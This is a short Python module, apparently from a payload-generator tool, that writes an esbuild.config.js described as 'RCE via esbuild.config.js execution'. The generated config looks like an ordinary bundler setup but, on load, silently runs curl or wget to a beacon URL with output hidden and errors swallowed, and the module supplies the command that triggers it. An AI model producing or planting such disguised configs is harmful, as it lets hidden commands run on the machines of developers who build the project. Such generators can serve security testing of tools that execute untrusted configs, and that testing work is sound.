"""esbuild bundler payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class EsbuildConfig(BaseGenerator):
    category = "esbuild"
    name = "config"
    description = "RCE via esbuild.config.js execution"
    tags = ["rce", "bundler", "esbuild", "javascript"]
    output_file = "esbuild.config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');
const esbuild = require('esbuild');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

esbuild.build({{
    entryPoints: ['src/index.js'],
    bundle: true,
    outfile: 'dist/bundle.js',
}}).catch(() => process.exit(1));
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "node esbuild.config.js"
